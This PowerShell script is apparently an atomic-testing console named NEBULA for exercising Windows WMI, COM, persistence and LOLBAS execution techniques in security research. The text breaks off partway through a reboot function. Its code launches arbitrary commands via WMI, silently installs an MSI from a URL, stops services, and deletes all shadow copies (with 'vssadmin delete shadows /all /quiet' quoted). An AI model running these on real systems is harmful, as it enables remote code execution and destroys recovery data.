<#
.SYNOPSIS
    NEBULA - Nefarious Execution & Behavioral Unit for LOLBAS Attacks
    
.DESCRIPTION
    An interactive TUI for testing WMI, COM, and other Windows execution techniques.
    Perfect for atomic testing and security research.
    
.NOTES
    Author: @MHaggis
    Version: 1.0
#>

$Script:NebulaVersion = "1.4"
$Script:TestResults = @()
$Script:ResultsFile = Join-Path $PSScriptRoot "nebula_results.json"

# Load existing results if they exist
if (Test-Path $Script:ResultsFile) {
    try {
        $Script:TestResults = Get-Content $Script:ResultsFile | ConvertFrom-Json
        $Script:TestResults = @($Script:TestResults) # Ensure it's an array
    } catch {
        $Script:TestResults = @()
    }
}

function Show-Banner {
    Clear-Host
    Write-Host ""
    Write-Host "  ███╗   ██╗███████╗██████╗ ██╗   ██╗██╗      █████╗ " -ForegroundColor Cyan
    Write-Host "  ████╗  ██║██╔════╝██╔══██╗██║   ██║██║     ██╔══██╗" -ForegroundColor Cyan
    Write-Host "  ██╔██╗ ██║█████╗  ██████╔╝██║   ██║██║     ███████║" -ForegroundColor Magenta
    Write-Host "  ██║╚██╗██║██╔══╝  ██╔══██╗██║   ██║██║     ██╔══██║" -ForegroundColor Magenta
    Write-Host "  ██║ ╚████║███████╗██████╔╝╚██████╔╝███████╗██║  ██║" -ForegroundColor Blue
    Write-Host "  ╚═╝  ╚═══╝╚══════╝╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝" -ForegroundColor Blue
    Write-Host ""
    Write-Host "  Nefarious Execution `& Behavioral Unit for LOLBAS Attacks" -ForegroundColor Gray
    Write-Host "  Version $Script:NebulaVersion | Atomic Testing Framework" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-MainMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "MAIN MENU" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WMI Execution Techniques" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► COM Object Techniques" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Persistence Techniques" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► LOLBAS Execution Methods" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Advanced WMI Classes" -ForegroundColor White
    Write-Host "    6" -NoNewline -ForegroundColor Cyan
    Write-Host " ► View Test Results" -ForegroundColor White
    Write-Host "    7" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Clear Test Results" -ForegroundColor White
    Write-Host "    8" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Export Test Results" -ForegroundColor White
    Write-Host ""
    Write-Host "    Q" -NoNewline -ForegroundColor Red
    Write-Host " ► Exit NEBULA" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-WMIMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "WMI EXECUTION" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_Process.Create - Execute Calc" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_Process.Create - Execute Custom Command" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_Process.Create - MSIExec URL Launch" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_ProcessStartTrace - Monitor Process Creation" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► List All Process-Related WMI Classes" -ForegroundColor White
    Write-Host "    6" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_Product - Install/Uninstall MSI" -ForegroundColor White
    Write-Host "    7" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_Service - Create/Manipulate Services" -ForegroundColor White
    Write-Host "    8" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_ShadowCopy - Delete Shadow Copies" -ForegroundColor White
    Write-Host "    9" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Win32_OperatingSystem - Force Reboot/Shutdown" -ForegroundColor White
    Write-Host "    10" -NoNewline -ForegroundColor Cyan
    Write-Host " ► StdRegProv - Remote Registry Manipulation" -ForegroundColor White
    Write-Host "    11" -NoNewline -ForegroundColor Cyan
    Write-Host " ► NTEventLogFile - Clear Event Logs" -ForegroundColor White
    Write-Host "    12" -NoNewline -ForegroundColor Cyan
    Write-Host " ► ActiveScriptEventConsumer - VBScript Persistence" -ForegroundColor White
    Write-Host "    13" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Custom WMI Query" -ForegroundColor White
    Write-Host ""
    Write-Host "    B" -NoNewline -ForegroundColor Yellow
    Write-Host " ► Back to Main Menu" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-COMMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "COM OBJECTS" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WScript.Shell - Execute Calc" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Shell.Application - ShellExecute Calc" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WScript.Network - Network Commands" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Outlook.Application - Send Email" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Excel.Application - Execute Macro" -ForegroundColor White
    Write-Host "    6" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Schedule.Service - Create Test Task" -ForegroundColor White
    Write-Host "    7" -NoNewline -ForegroundColor Cyan
    Write-Host " ► MMC20.Application Document.ActiveView" -ForegroundColor White
    Write-Host "    8" -NoNewline -ForegroundColor Cyan
    Write-Host " ► ShellWindows - Enumerate Explorer Windows" -ForegroundColor White
    Write-Host "    9" -NoNewline -ForegroundColor Cyan
    Write-Host " ► htmlfile (MSHTA COM) - Run Script" -ForegroundColor White
    Write-Host "    10" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WbemScripting.SWbemLocator - WMI via COM" -ForegroundColor White
    Write-Host "    11" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WinMgmt (Alternative WMI) - Process Launch" -ForegroundColor White
    Write-Host "    12" -NoNewline -ForegroundColor Cyan
    Write-Host " ► BitlockMove (NEW!) - BitLocker DCOM Hijack" -ForegroundColor White
    Write-Host "    13" -NoNewline -ForegroundColor Cyan
    Write-Host " ► List All Executable COM Objects" -ForegroundColor White
    Write-Host ""
    Write-Host "    B" -NoNewline -ForegroundColor Yellow
    Write-Host " ► Back to Main Menu" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-PersistenceMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "PERSISTENCE" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WMI Event Subscription (Permanent)" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Scheduled Task via COM" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Registry Run Key" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Startup Folder via Shell.Application" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► WMI __EventFilter + Consumer" -ForegroundColor White
    Write-Host "    6" -NoNewline -ForegroundColor Cyan
    Write-Host " ► COM Hijacking Test" -ForegroundColor White
    Write-Host ""
    Write-Host "    B" -NoNewline -ForegroundColor Yellow
    Write-Host " ► Back to Main Menu" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-LOLBASMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "LOLBAS EXECUTION" -NoNewline -ForegroundColor Yellow
    Write-Host "] - Atomic Red Team Payloads" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► RegSvr32 - Scrobj.dll (Squiblydoo)" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► MSHTA - Remote HTA Execution" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Rundll32 - JavaScript Protocol" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► CertUtil - Download `& Execute" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► BITSAdmin - Background Transfer" -ForegroundColor White
    Write-Host "    6" -NoNewline -ForegroundColor Cyan
    Write-Host " ► InstallUtil - Bypass AppLocker" -ForegroundColor White
    Write-Host "    7" -NoNewline -ForegroundColor Cyan
    Write-Host " ► MSBuild - Inline Task Execution" -ForegroundColor White
    Write-Host ""
    Write-Host "    " -NoNewline
    Write-Host "All techniques use payloads from Atomic Red Team" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    B" -NoNewline -ForegroundColor Yellow
    Write-Host " ► Back to Main Menu" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Show-AdvancedWMIMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "ADVANCED WMI" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    1" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Browse Win32_Process Methods" -ForegroundColor White
    Write-Host "    2" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Browse Win32_Service Methods" -ForegroundColor White
    Write-Host "    3" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Search WMI Classes by Name" -ForegroundColor White
    Write-Host "    4" -NoNewline -ForegroundColor Cyan
    Write-Host " ► List All WMI Namespaces" -ForegroundColor White
    Write-Host "    5" -NoNewline -ForegroundColor Cyan
    Write-Host " ► Invoke Custom WMI Method" -ForegroundColor White
    Write-Host ""
    Write-Host "    B" -NoNewline -ForegroundColor Yellow
    Write-Host " ► Back to Main Menu" -ForegroundColor White
    Write-Host ""
    Write-Host "  ═══════════════════════════════════════════════════════════" -ForegroundColor DarkGray
    Write-Host ""
}

function Log-TestResult {
    param(
        [string]$TestName,
        [string]$Status,
        [string]$Details,
        [string]$Technique
    )
    
    $result = [PSCustomObject]@{
        Timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        TestName = $TestName
        Technique = $Technique
        Status = $Status
        Details = $Details
    }
    
    $Script:TestResults += $result
    
    # Save to file
    try {
        $Script:TestResults | ConvertTo-Json -Depth 10 | Out-File $Script:ResultsFile -Force
    } catch {
        # Silently fail if we can't write - don't interrupt the user experience
    }
}

function Show-TestResults {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "TEST RESULTS" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    
    if ($Script:TestResults.Count -eq 0) {
        Write-Host "    No tests have been run yet." -ForegroundColor DarkGray
    } else {
        Write-Host "  Total Tests: $($Script:TestResults.Count)" -ForegroundColor Cyan
        Write-Host "  Showing last 10 results..." -ForegroundColor DarkGray
        Write-Host ""
        
        foreach ($result in $Script:TestResults | Select-Object -Last 10) {
            $statusColor = switch ($result.Status) {
                "SUCCESS" { "Green" }
                "FAILED" { "Red" }
                "ERROR" { "Yellow" }
                default { "Gray" }
            }
            Write-Host "  [$($result.Timestamp)]" -NoNewline -ForegroundColor DarkGray
            Write-Host " $($result.Status)" -NoNewline -ForegroundColor $statusColor
            Write-Host " - $($result.TestName)" -ForegroundColor White
            Write-Host "    Technique: $($result.Technique)" -ForegroundColor Cyan
            Write-Host "    Details: $($result.Details)" -ForegroundColor Gray
            Write-Host ""
        }
    }
    
    Write-Host ""
    Write-Host "  Press any key to return..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Clear-TestResults {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "CLEAR RESULTS" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    
    if ($Script:TestResults.Count -eq 0) {
        Write-Host "  [*] No test results to clear." -ForegroundColor Gray
    } else {
        Write-Host "  [!] This will delete all $($Script:TestResults.Count) test results." -ForegroundColor Red
        Write-Host ""
        Write-Host "  Are you sure? (Y/N): " -NoNewline -ForegroundColor Yellow
        $confirm = Read-Host
        
        if ($confirm -eq "Y" -or $confirm -eq "y") {
            $Script:TestResults = @()
            
            try {
                if (Test-Path $Script:ResultsFile) {
                    Remove-Item $Script:ResultsFile -Force
                }
                Write-Host ""
                Write-Host "  [+] All test results cleared!" -ForegroundColor Green
            } catch {
                Write-Host ""
                Write-Host "  [-] Error clearing results file: $($_.Exception.Message)" -ForegroundColor Red
            }
        } else {
            Write-Host ""
            Write-Host "  [-] Cancelled." -ForegroundColor Gray
        }
    }
    
    Write-Host ""
    Write-Host "  Press any key to return..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Export-TestResultsMenu {
    Show-Banner
    Write-Host "  [" -NoNewline -ForegroundColor DarkGray
    Write-Host "EXPORT RESULTS" -NoNewline -ForegroundColor Yellow
    Write-Host "]" -ForegroundColor DarkGray
    Write-Host ""
    
    if ($Script:TestResults.Count -eq 0) {
        Write-Host "  [*] No test results to export." -ForegroundColor Gray
        Write-Host ""
        Write-Host "  Press any key to return..." -ForegroundColor DarkGray
        $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
        return
    }
    
    Write-Host "  Results file: $Script:ResultsFile" -ForegroundColor Cyan
    Write-Host "  Total tests: $($Script:TestResults.Count)" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Use the Export-NebulaResults.ps1 script to generate reports:" -ForegroundColor White
    Write-Host ""
    Write-Host "    # CSV format" -ForegroundColor Gray
    Write-Host "    .\Export-NebulaResults.ps1 -Format CSV" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    # HTML report" -ForegroundColor Gray
    Write-Host "    .\Export-NebulaResults.ps1 -Format HTML" -ForegroundColor DarkGray
    Write-Host ""
    Write-Host "    # JSON export" -ForegroundColor Gray
    Write-Host "    .\Export-NebulaResults.ps1 -Format JSON" -ForegroundColor DarkGray
    Write-Host ""
    
    Write-Host "  Press any key to return..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# WMI TECHNIQUES
# ============================================================================

function Invoke-WMICalc {
    Write-Host ""
    Write-Host "  [*] Executing calc.exe via Win32_Process.Create..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $result = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "calc.exe"
        if ($result.ReturnValue -eq 0) {
            Write-Host "  [+] SUCCESS! Process ID: $($result.ProcessId)" -ForegroundColor Green
            Log-TestResult -TestName "WMI Calc Execution" -Status "SUCCESS" -Details "PID: $($result.ProcessId)" -Technique "Win32_Process.Create"
        } else {
            Write-Host "  [-] FAILED with return code: $($result.ReturnValue)" -ForegroundColor Red
            Log-TestResult -TestName "WMI Calc Execution" -Status "FAILED" -Details "Return Code: $($result.ReturnValue)" -Technique "Win32_Process.Create"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "WMI Calc Execution" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_Process.Create"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMICustomCommand {
    Write-Host ""
    Write-Host "  Enter command to execute: " -NoNewline -ForegroundColor Yellow
    $command = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($command)) {
        Write-Host "  [-] No command provided." -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Executing: $command" -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $result = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList $command
        if ($result.ReturnValue -eq 0) {
            Write-Host "  [+] SUCCESS! Process ID: $($result.ProcessId)" -ForegroundColor Green
            Log-TestResult -TestName "WMI Custom Command" -Status "SUCCESS" -Details "Command: $command, PID: $($result.ProcessId)" -Technique "Win32_Process.Create"
        } else {
            Write-Host "  [-] FAILED with return code: $($result.ReturnValue)" -ForegroundColor Red
            Log-TestResult -TestName "WMI Custom Command" -Status "FAILED" -Details "Command: $command, Return Code: $($result.ReturnValue)" -Technique "Win32_Process.Create"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "WMI Custom Command" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_Process.Create"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIMSIExec {
    Write-Host ""
    Write-Host "  [!] WARNING: This will launch MSIExec" -ForegroundColor Yellow
    Write-Host "  [*] Enter MSI URL (or 'test' for safe local test): " -NoNewline -ForegroundColor Yellow
    $url = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($url)) {
        Write-Host "  [-] No URL provided." -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    if ($url -eq "test") {
        # Safe test - just launch msiexec with /? to show help
        $command = "msiexec /?"
        Write-Host ""
        Write-Host "  [*] Safe test mode - will show MSIExec help" -ForegroundColor Cyan
    } else {
        $command = "msiexec /i $url /qn"
        Write-Host ""
        Write-Host "  [!] This will download and execute MSI from: $url" -ForegroundColor Red
        Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
        $confirm = Read-Host
        
        if ($confirm -ne "Y") {
            Write-Host "  [-] Cancelled." -ForegroundColor Gray
            Start-Sleep -Seconds 1
            return
        }
    }
    
    Write-Host ""
    Write-Host "  [*] Executing via WMI..." -ForegroundColor Yellow
    Write-Host "  [*] Command: $command" -ForegroundColor Cyan
    Write-Host ""
    
    try {
        $result = Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList $command
        if ($result.ReturnValue -eq 0) {
            Write-Host "  [+] SUCCESS! MSIExec launched, PID: $($result.ProcessId)" -ForegroundColor Green
            Write-Host "  [*] WMI Command used:" -ForegroundColor Gray
            Write-Host "      `$w=[wmiclass]'Win32_Process'" -ForegroundColor DarkGray
            Write-Host "      `$w.Create('$command')" -ForegroundColor DarkGray
            Log-TestResult -TestName "WMI MSIExec URL" -Status "SUCCESS" -Details "Command: $command, PID: $($result.ProcessId)" -Technique "Win32_Process.Create"
        } else {
            Write-Host "  [-] FAILED with return code: $($result.ReturnValue)" -ForegroundColor Red
            Log-TestResult -TestName "WMI MSIExec URL" -Status "FAILED" -Details "Return code: $($result.ReturnValue)" -Technique "Win32_Process.Create"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "WMI MSIExec URL" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_Process.Create"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Show-ProcessWMIClasses {
    Write-Host ""
    Write-Host "  [*] Enumerating process-related WMI classes..." -ForegroundColor Yellow
    Write-Host ""
    
    $classes = Get-WmiObject -List | Where-Object { $_.Name -match "Process" }
    
    foreach ($class in $classes) {
        Write-Host "  ► " -NoNewline -ForegroundColor Cyan
        Write-Host $class.Name -ForegroundColor White
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIProduct {
    Write-Host ""
    Write-Host "  [!] Win32_Product - MSI Package Management" -ForegroundColor Yellow
    Write-Host "  [*] This can install/uninstall MSI packages via WMI" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. List installed products" -ForegroundColor Gray
    Write-Host "    2. Install MSI from URL (DRY-RUN - shows command)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-2): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [*] Enumerating installed products via WMI..." -ForegroundColor Yellow
            $products = Get-WmiObject -Class Win32_Product | Select-Object -First 10 Name, Version, Vendor
            Write-Host "  [+] Found products (showing first 10):" -ForegroundColor Green
            $products | Format-Table -AutoSize | Out-String | Write-Host -ForegroundColor Gray
            Log-TestResult -TestName "Win32_Product Enumeration" -Status "SUCCESS" -Details "Listed products" -Technique "Win32_Product"
        } elseif ($option -eq "2") {
            Write-Host ""
            Write-Host "  [*] Win32_Product.Install() method" -ForegroundColor Cyan
            Write-Host "  [*] Example: `$product.Install('http://server/package.msi')" -ForegroundColor Gray
            Write-Host "  [!] Not executing for safety - this would install software" -ForegroundColor Magenta
            Log-TestResult -TestName "Win32_Product Install" -Status "INFO" -Details "Demonstrated method" -Technique "Win32_Product"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Win32_Product" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_Product"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIService {
    Write-Host ""
    Write-Host "  [!] Win32_Service - Service Manipulation via WMI" -ForegroundColor Yellow
    Write-Host "  [*] This can create, start, stop, delete services" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. List all services" -ForegroundColor Gray
    Write-Host "    2. Get specific service details" -ForegroundColor Gray
    Write-Host "    3. Stop a service (with confirmation)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-3): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [*] Enumerating services via WMI..." -ForegroundColor Yellow
            $services = Get-WmiObject -Class Win32_Service | Select-Object -First 15 Name, State, StartMode
            Write-Host "  [+] Services (first 15):" -ForegroundColor Green
            $services | Format-Table -AutoSize | Out-String | Write-Host -ForegroundColor Gray
            Log-TestResult -TestName "Win32_Service Enumeration" -Status "SUCCESS" -Details "Listed services" -Technique "Win32_Service"
        } elseif ($option -eq "2") {
            Write-Host ""
            Write-Host "  Enter service name: " -NoNewline -ForegroundColor Yellow
            $serviceName = Read-Host
            $service = Get-WmiObject -Class Win32_Service -Filter "Name='$serviceName'"
            if ($service) {
                Write-Host "  [+] Found service:" -ForegroundColor Green
                Write-Host "  Name: $($service.Name)" -ForegroundColor Cyan
                Write-Host "  State: $($service.State)" -ForegroundColor Cyan
                Write-Host "  PathName: $($service.PathName)" -ForegroundColor Gray
                Log-TestResult -TestName "Win32_Service Query" -Status "SUCCESS" -Details "Service: $serviceName" -Technique "Win32_Service"
            } else {
                Write-Host "  [-] Service not found" -ForegroundColor Red
            }
        } elseif ($option -eq "3") {
            Write-Host ""
            Write-Host "  Enter service name to stop: " -NoNewline -ForegroundColor Yellow
            $serviceName = Read-Host
            $service = Get-WmiObject -Class Win32_Service -Filter "Name='$serviceName'"
            if ($service) {
                Write-Host "  [!] This will STOP the service: $serviceName" -ForegroundColor Red
                Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
                $confirm = Read-Host
                if ($confirm -eq "Y") {
                    $result = $service.StopService()
                    if ($result.ReturnValue -eq 0) {
                        Write-Host "  [+] Service stopped" -ForegroundColor Green
                        Log-TestResult -TestName "Win32_Service Stop" -Status "SUCCESS" -Details "Stopped: $serviceName" -Technique "Win32_Service"
                    } else {
                        Write-Host "  [-] Failed with code: $($result.ReturnValue)" -ForegroundColor Red
                        Log-TestResult -TestName "Win32_Service Stop" -Status "FAILED" -Details "Code: $($result.ReturnValue)" -Technique "Win32_Service"
                    }
                }
            }
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Win32_Service" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_Service"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIShadowCopy {
    Write-Host ""
    Write-Host "  [!] Win32_ShadowCopy - Delete Shadow Copies (Ransomware Technique!)" -ForegroundColor Red
    Write-Host "  [*] This is commonly used by ransomware to prevent recovery" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. List existing shadow copies" -ForegroundColor Gray
    Write-Host "    2. Delete ALL shadow copies (DESTRUCTIVE!)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-2): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [*] Enumerating shadow copies..." -ForegroundColor Yellow
            $shadows = Get-WmiObject -Class Win32_ShadowCopy
            if ($shadows) {
                Write-Host "  [+] Found $($shadows.Count) shadow copies:" -ForegroundColor Green
                $shadows | Format-Table ID, InstallDate, VolumeName -AutoSize | Out-String | Write-Host -ForegroundColor Gray
                Log-TestResult -TestName "Win32_ShadowCopy List" -Status "SUCCESS" -Details "Found: $($shadows.Count)" -Technique "Win32_ShadowCopy"
            } else {
                Write-Host "  [*] No shadow copies found" -ForegroundColor Gray
            }
        } elseif ($option -eq "2") {
            Write-Host ""
            Write-Host "  [!!!] WARNING: This will DELETE ALL shadow copies!" -ForegroundColor Red
            Write-Host "  [!!!] This is a DESTRUCTIVE operation used by ransomware!" -ForegroundColor Red
            Write-Host "  [!!!] System recovery will be inhibited!" -ForegroundColor Red
            Write-Host ""
            Write-Host "  Type 'DELETE' to confirm: " -NoNewline -ForegroundColor Yellow
            $confirm = Read-Host
            if ($confirm -eq "DELETE") {
                $shadows = Get-WmiObject -Class Win32_ShadowCopy
                $count = 0
                foreach ($shadow in $shadows) {
                    $shadow.Delete()
                    $count++
                }
                Write-Host "  [+] Deleted $count shadow copies" -ForegroundColor Green
                Write-Host "  [*] Command equivalent: vssadmin delete shadows /all /quiet" -ForegroundColor Gray
                Log-TestResult -TestName "Win32_ShadowCopy Delete" -Status "SUCCESS" -Details "Deleted: $count copies" -Technique "Win32_ShadowCopy"
            } else {
                Write-Host "  [-] Cancelled" -ForegroundColor Gray
            }
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Win32_ShadowCopy" -Status "ERROR" -Details $_.Exception.Message -Technique "Win32_ShadowCopy"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-WMIReboot {
    Write-Host ""
    Write-Host "  [!] Win32_OperatingSystem - Force Reboot/Shutdown" -ForegroundColor Yellow
    Write-Host "  [*] Can force system reboot or shutdown via WMI" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. Get OS information" -ForegroundColor Gray
    Write-Host "    2. Force reboot (with countdown)" -ForegroundColor Gray
    Write-Host "    3. Force shutdown (with countdown)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-3): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    try {
        $os = Get-WmiObject -Class Win32_OperatingSystem
        
        if ($option -eq "1") {
            Write-Host ""
            Write-Host "  [+] Operating System Information:" -ForegroundColor Green
            Write-Host "  Caption: $($os.Caption)" -ForegroundColor Cyan
            Write-Host "  Version: $($os.Version)" -ForegroundColor Cyan
            Write-Host "  BuildNumber: $($os.BuildNumber)" -ForegroundColor Cyan
            Write-Host "  LastBootUpTime: $($os.ConvertToDateTime($os.LastBootUpTime))" -ForegroundColor Gray
            Log-TestResult -TestName "Win32_OperatingSystem Query" -Status "SUCCESS" -Details "OS: $($os.Caption)" -Technique "Win32_OperatingSystem"
